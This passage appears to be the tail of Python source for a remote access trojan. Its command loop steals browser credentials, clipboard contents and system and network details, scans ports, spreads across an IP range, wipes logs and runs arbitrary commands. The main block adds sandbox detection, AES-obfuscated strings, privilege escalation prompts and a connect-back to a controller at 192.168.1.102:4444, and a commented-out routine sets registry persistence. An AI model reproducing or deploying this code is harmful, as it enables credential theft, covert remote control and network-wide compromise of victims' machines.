                send({"message": "Extracted browser credentials", "credentials": creds})
            elif command == 'steal_clipboard':
                clipboard_content = capture_clipboard()
                send({"message": "Captured clipboard content", "clipboard": clipboard_content})
            elif command == 'steal_info':
                info = steal_system_info()
                send({"message": "Stolen system information", "info": info})
            elif command == 'network_info':
                network_info = get_network_info()
                send({"message": "Extracted network information", "network_info": network_info})
            elif command.startswith('port_scan'):
                _, target_ip, start_port, end_port = command.split()
                start_port, end_port = int(start_port), int(end_port)
                scan_results = advanced_port_scan(target_ip, start_port, end_port)
                formatted_results = format_port_results(scan_results)
                send(formatted_results)
            elif command == 'reboot':
                send("Rebooting target system...")
                reboot_system()
            elif command == 'turn_off':
                send("Turning off target system...")
                turn_off_system()
            elif command == 'anti_forensics':
                send("Deleting logs from target computer...")
                anti_forensics()
            elif command.startswith('spread '):
                ip_range = command.split(' ')[1]
                spread_to_network(ip_range)
            elif command.startswith('scan_network'):
                ip_range = command.split()[1]
                clients = scan(ip_range)
                formatted_results = format_scan_results(clients)
                send(formatted_results)
            else:
                try:
                    result = run_command(command)
                    send(result)
                except Exception as e:
                    send(str(e))
        except KeyboardInterrupt:
            break
        except Exception as e:
            send(f"Error: {str(e)}")

import winreg as reg

# def add_to_registry():
#     try:
#         file_path = os.path.abspath(sys.argv[0])
#         key = reg.HKEY_CURRENT_USER
#         key_value = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        
#         open_key = reg.OpenKey(key, key_value, 0, reg.KEY_ALL_ACCESS)
#         reg.SetValueEx(open_key, "MyPersistentScript", 0, reg.REG_SZ, file_path)
#         reg.CloseKey(open_key)
#         print("Successfully added to registry")
#     except Exception as e:
#         send(f"Error adding to registry: {e}")

if __name__ == '__main__':
    try:
        if is_sandbox():
            print(aes_decrypt_string(obf_strings["sandbox_detected"], AES_KEY, AES_IV))
            # self_destruct()

        # add_to_registry()

        if not is_admin():
            if request_admin_privileges():
                print("Running with administrative privileges.")
                server('192.168.1.102', 4444)  
                run()
            else:
                print("Running with user privileges.")
                server('192.168.1.102', 4444)  
                run()
        else:
            print("Running with administrative privileges.")
            server('192.168.1.102', 4444)  
            run()
    except Exception as e:
        send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")
